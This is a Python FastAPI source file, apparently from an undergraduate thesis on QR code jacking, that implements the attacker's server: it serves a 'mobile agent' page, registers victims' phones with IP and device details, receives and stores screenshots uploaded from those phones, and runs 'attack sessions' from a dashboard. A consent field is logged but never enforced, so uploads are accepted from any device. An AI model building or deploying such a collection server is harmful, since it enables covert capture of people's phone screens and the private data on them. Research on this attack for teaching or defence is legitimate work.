"""
Sistema Atacante Real - QR Code Jacking TCC
===========================================

Sistema principal para receber dados reais dos dispositivos móveis.
Implementa servidor HTTP, captura de screenshots e gerenciamento de sessões.
"""

import asyncio
import os
from datetime import datetime
from pathlib import Path
from uuid import uuid4

import uvicorn
from fastapi import FastAPI, File, Form, HTTPException, Request, UploadFile
from fastapi.responses import FileResponse, HTMLResponse, JSONResponse
from fastapi.staticfiles import StaticFiles
from fastapi.templating import Jinja2Templates
from loguru import logger

from .config import settings
from .database import Device, Screenshot, Session, db_manager, init_database


class AttackerSystem:
    """Sistema principal do atacante para receber dados reais."""

    def __init__(self):
        self.app = FastAPI(
            title=settings.app_name,
            version=settings.app_version,
            description="Sistema de ataque ético QR Code Jacking para TCC",
        )
        self.connected_devices: dict[str, dict] = {}
        self.active_sessions: dict[str, Session] = {}
        self.screenshot_queue: list[dict] = []

        # Configurar logging
        self._setup_logging()

        # Configurar rotas
        self._setup_routes()

        # Configurar templates
        self.templates = Jinja2Templates(directory="templates")

        # Configurar arquivos estáticos
        self.app.mount("/static", StaticFiles(directory="static"), name="static")

    def _setup_logging(self):
        """Configura o sistema de logging."""
        logger.add(
            settings.logging.file,
            rotation=settings.logging.max_size,
            retention=settings.logging.backup_count,
            level=settings.logging.level,
            format="{time:YYYY-MM-DD HH:mm:ss} | {level} | {message}",
        )

    def _setup_routes(self):
        """Configura todas as rotas da API."""

        @self.app.get("/", response_class=HTMLResponse)
        async def dashboard(request: Request):
            """Dashboard principal do atacante."""
            devices = db_manager.get_active_devices()
            recent_screenshots = db_manager.get_recent_screenshots(limit=20)

            return self.templates.TemplateResponse(
                "dashboard.html",
                {
                    "request": request,
                    "devices": devices,
                    "screenshots": recent_screenshots,
                    "connected_count": len(self.connected_devices),
                    "active_sessions": len(self.active_sessions),
                },
            )

        @self.app.get("/mobile-agent")
        async def mobile_agent(request: Request):
            """Página do agente móvel para captura de dados."""
            return self.templates.TemplateResponse(
                "mobile_agent.html",
                {
                    "request": request,
                    "server_url": f"http://{request.client.host}:{settings.server.port}",
                },
            )

        @self.app.post("/api/register-device")
        async def register_device(
            device_id: str = Form(...),
            ip_address: str = Form(...),
            user_agent: str = Form(...),
            device_type: str = Form(...),
            os_version: str = Form(...),
            browser_version: str = Form(...),
            screen_resolution: str = Form(...),
            consent_given: bool = Form(False),
        ):
            """Registra um novo dispositivo no sistema."""
            try:
                # Verificar se dispositivo já existe
                existing_device = db_manager.get_device(device_id)

                if existing_device:
                    # Atualizar informações do dispositivo
                    existing_device.last_seen = datetime.utcnow()
                    existing_device.is_active = True
                    if consent_given:
                        existing_device.consent_given = True
                        existing_device.consent_timestamp = datetime.utcnow()

                    # Log do evento
                    db_manager.log_attack_event(
                        "INFO",
                        f"Dispositivo {device_id} reconectado",
                        device_id=existing_device.id,
                        ip_address=ip_address,
                    )

                    return JSONResponse(
                        {
                            "status": "success",
                            "message": "Dispositivo atualizado",
                            "device_id": device_id,
                        }
                    )

                # Criar novo dispositivo
                device = db_manager.create_device(
                    device_id=device_id,
                    ip_address=ip_address,
                    user_agent=user_agent,
                    device_type=device_type,
                    os_version=os_version,
                    browser_version=browser_version,
                    screen_resolution=screen_resolution,
                    consent_given=consent_given,
                    consent_timestamp=datetime.utcnow() if consent_given else None,
                )

                # Adicionar à lista de dispositivos conectados
                self.connected_devices[device_id] = {
                    "device": device,
                    "connected_at": datetime.utcnow(),
                    "last_activity": datetime.utcnow(),
                    "screenshot_count": 0,
                }

                # Log do evento
                db_manager.log_attack_event(
                    "INFO",
                    f"Novo dispositivo registrado: {device_id}",
                    device_id=device.id,
                    ip_address=ip_address,
                )

                logger.info(f"Dispositivo registrado: {device_id} ({ip_address})")

                return JSONResponse(
                    {
                        "status": "success",
                        "message": "Dispositivo registrado com sucesso",
                        "device_id": device_id,
                    }
                )

            except Exception as e:
                logger.error(f"Erro ao registrar dispositivo: {e!s}")
                db_manager.log_attack_event(
                    "ERROR",
                    f"Erro ao registrar dispositivo {device_id}: {e!s}",
                    ip_address=ip_address,
                )
                raise HTTPException(status_code=500, detail=str(e)) from e

        @self.app.post("/api/upload-screenshot")
        async def upload_screenshot(
            device_id: str = Form(...),
            screenshot: UploadFile = File(...),
            timestamp: str = Form(...),
            width: int = Form(...),
            height: int = Form(...),
        ):
            """Recebe screenshot real do dispositivo móvel."""
            try:
                # Verificar se dispositivo existe
                device = db_manager.get_device(device_id)
                if not device:
                    raise HTTPException(
                        status_code=404, detail="Dispositivo não encontrado"
                    )

                # Criar nome único para o arquivo
                timestamp_obj = datetime.fromisoformat(timestamp)
                filename = f"{device_id}_{timestamp_obj.strftime('%Y%m%d_%H%M%S')}.png"
                file_path = Path("screenshots") / filename

                # Garantir que o diretório existe
                file_path.parent.mkdir(exist_ok=True)

                # Salvar arquivo
                with open(file_path, "wb") as f:
                    content = await screenshot.read()
                    f.write(content)

                # Registrar no banco de dados
                screenshot_record = db_manager.create_screenshot(
                    device_id=device_id,
                    filename=filename,
                    file_path=str(file_path),
                    file_size=len(content),
                    width=width,
                    height=height,
                    captured_at=timestamp_obj,
                )

                # Atualizar contador do dispositivo
                if device_id in self.connected_devices:
                    self.connected_devices[device_id]["screenshot_count"] += 1
                    self.connected_devices[device_id]["last_activity"] = (
                        datetime.utcnow()
                    )

                # Log do evento
                db_manager.log_attack_event(
                    "INFO",
                    f"Screenshot recebido de {device_id}",
                    device_id=device.id,
                    ip_address=device.ip_address,
                )

                logger.info(f"Screenshot recebido: {filename} de {device_id}")

                return JSONResponse(
                    {
                        "status": "success",
                        "message": "Screenshot recebido com sucesso",
                        "screenshot_id": str(screenshot_record.id),
                        "filename": filename,
                    }
                )

            except Exception as e:
                logger.error(f"Erro ao processar screenshot: {e!s}")
                db_manager.log_attack_event(
                    "ERROR", f"Erro ao processar screenshot de {device_id}: {e!s}"
                )
                raise HTTPException(status_code=500, detail=str(e)) from e

        @self.app.get("/api/screenshots/{device_id}")
        async def get_device_screenshots(device_id: str, limit: int = 50):
            """Obtém screenshots de um dispositivo específico."""
            try:
                screenshots = db_manager.get_device_screenshots(device_id, limit)

                return JSONResponse(
                    {
                        "status": "success",
                        "device_id": device_id,
                        "screenshots": [
                            {
                                "id": str(s.id),
                                "filename": s.filename,
                                "captured_at": s.captured_at.isoformat(),
                                "width": s.width,
                                "height": s.height,
                                "file_size": s.file_size,
                            }
                            for s in screenshots
                        ],
                    }
                )

            except Exception as e:
                logger.error(f"Erro ao obter screenshots: {e!s}")
                raise HTTPException(status_code=500, detail=str(e)) from e

        @self.app.get("/api/screenshot/{screenshot_id}")
        async def get_screenshot_file(screenshot_id: str):
            """Serve arquivo de screenshot."""
            try:
                # Buscar screenshot no banco
                with db_manager.SessionLocal() as session:
                    screenshot = (
                        session.query(Screenshot)
                        .filter(Screenshot.id == screenshot_id)
                        .first()
                    )

                    if not screenshot:
                        raise HTTPException(
                            status_code=404, detail="Screenshot não encontrado"
                        )

                    if not os.path.exists(screenshot.file_path):
                        raise HTTPException(
                            status_code=404, detail="Arquivo não encontrado"
                        )

                    return FileResponse(
                        screenshot.file_path,
                        media_type="image/png",
                        filename=screenshot.filename,
                    )

            except Exception as e:
                logger.error(f"Erro ao servir screenshot: {e!s}")
                raise HTTPException(status_code=500, detail=str(e)) from e

        @self.app.get("/api/devices")
        async def get_connected_devices():
            """Obtém lista de dispositivos conectados."""
            devices = []
            for device_id, info in self.connected_devices.items():
                device = info["device"]
                devices.append(
                    {
                        "device_id": device_id,
                        "ip_address": device.ip_address,
                        "device_type": device.device_type,
                        "os_version": device.os_version,
                        "connected_at": info["connected_at"].isoformat(),
                        "last_activity": info["last_activity"].isoformat(),
                        "screenshot_count": info["screenshot_count"],
                        "consent_given": device.consent_given,
                    }
                )

            return JSONResponse(
                {"status": "success", "devices": devices, "total": len(devices)}
            )

        @self.app.get("/api/stats")
        async def get_system_stats():
            """Obtém estatísticas do sistema."""
            try:
                with db_manager.SessionLocal() as session:
                    total_devices = session.query(Device).count()
                    active_devices = (
                        session.query(Device).filter(Device.is_active).count()
                    )
                    total_screenshots = session.query(Screenshot).count()
                    total_sessions = session.query(Session).count()

                return JSONResponse(
                    {
                        "status": "success",
                        "stats": {
                            "total_devices": total_devices,
                            "active_devices": active_devices,
                            "connected_devices": len(self.connected_devices),
                            "total_screenshots": total_screenshots,
                            "total_sessions": total_sessions,
                            "active_sessions": len(self.active_sessions),
                        },
                    }
                )

            except Exception as e:
                logger.error(f"Erro ao obter estatísticas: {e!s}")
                raise HTTPException(status_code=500, detail=str(e)) from e

        @self.app.post("/api/start-session")
        async def start_attack_session(device_id: str = Form(...)):
            """Inicia uma nova sessão de ataque."""
            try:
                device = db_manager.get_device(device_id)
                if not device:
                    raise HTTPException(
                        status_code=404, detail="Dispositivo não encontrado"
                    )

                session_token = str(uuid4())
                session = db_manager.create_session(device_id, session_token)

                self.active_sessions[session_token] = session

                # Log do evento
                db_manager.log_attack_event(
                    "INFO",
                    f"Sessão de ataque iniciada para {device_id}",
                    device_id=device.id,
                    session_id=session.id,
                )

                logger.info(f"Sessão iniciada: {session_token} para {device_id}")

                return JSONResponse(
                    {
                        "status": "success",
                        "session_token": session_token,
                        "session_id": str(session.id),
                    }
                )

            except Exception as e:
                logger.error(f"Erro ao iniciar sessão: {e!s}")
                raise HTTPException(status_code=500, detail=str(e)) from e

        @self.app.post("/api/end-session")
        async def end_attack_session(session_token: str = Form(...)):
            """Finaliza uma sessão de ataque."""
            try:
                if session_token not in self.active_sessions:
                    raise HTTPException(status_code=404, detail="Sessão não encontrada")

                session = self.active_sessions[session_token]
                session.ended_at = datetime.utcnow()
                session.is_active = False

                # Atualizar no banco
                with db_manager.SessionLocal() as db_session:
                    db_session.merge(session)
                    db_session.commit()

                # Remover da lista ativa
                del self.active_sessions[session_token]

                # Log do evento
                db_manager.log_attack_event(
                    "INFO",
                    f"Sessão de ataque finalizada: {session_token}",
                    session_id=session.id,
                )

                logger.info(f"Sessão finalizada: {session_token}")

                return JSONResponse(
                    {"status": "success", "message": "Sessão finalizada com sucesso"}
                )

            except Exception as e:
                logger.error(f"Erro ao finalizar sessão: {e!s}")
                raise HTTPException(status_code=500, detail=str(e)) from e

    async def start_server(self):
        """Inicia o servidor do sistema atacante."""
        try:
            # Inicializar banco de dados
            init_database()
            logger.info("Banco de dados inicializado")

            # Configurar servidor
            config = uvicorn.Config(
                app=self.app,
                host=settings.server.host,
                port=settings.server.port,
                reload=settings.server.reload,
                log_level=settings.logging.level.lower(),
            )

            server = uvicorn.Server(config)
            logger.info(
                f"Servidor iniciado em http://{settings.server.host}:{settings.server.port}"
            )

            # Iniciar servidor
            await server.serve()

        except Exception as e:
            logger.error(f"Erro ao iniciar servidor: {e!s}")
            raise


def main():
    """Função principal para executar o sistema atacante."""
    attacker = AttackerSystem()

    try:
        asyncio.run(attacker.start_server())
    except KeyboardInterrupt:
        logger.info("Sistema interrompido pelo usuário")
    except Exception as e:
        logger.error(f"Erro fatal: {e!s}")
        raise


if __name__ == "__main__":
    main()
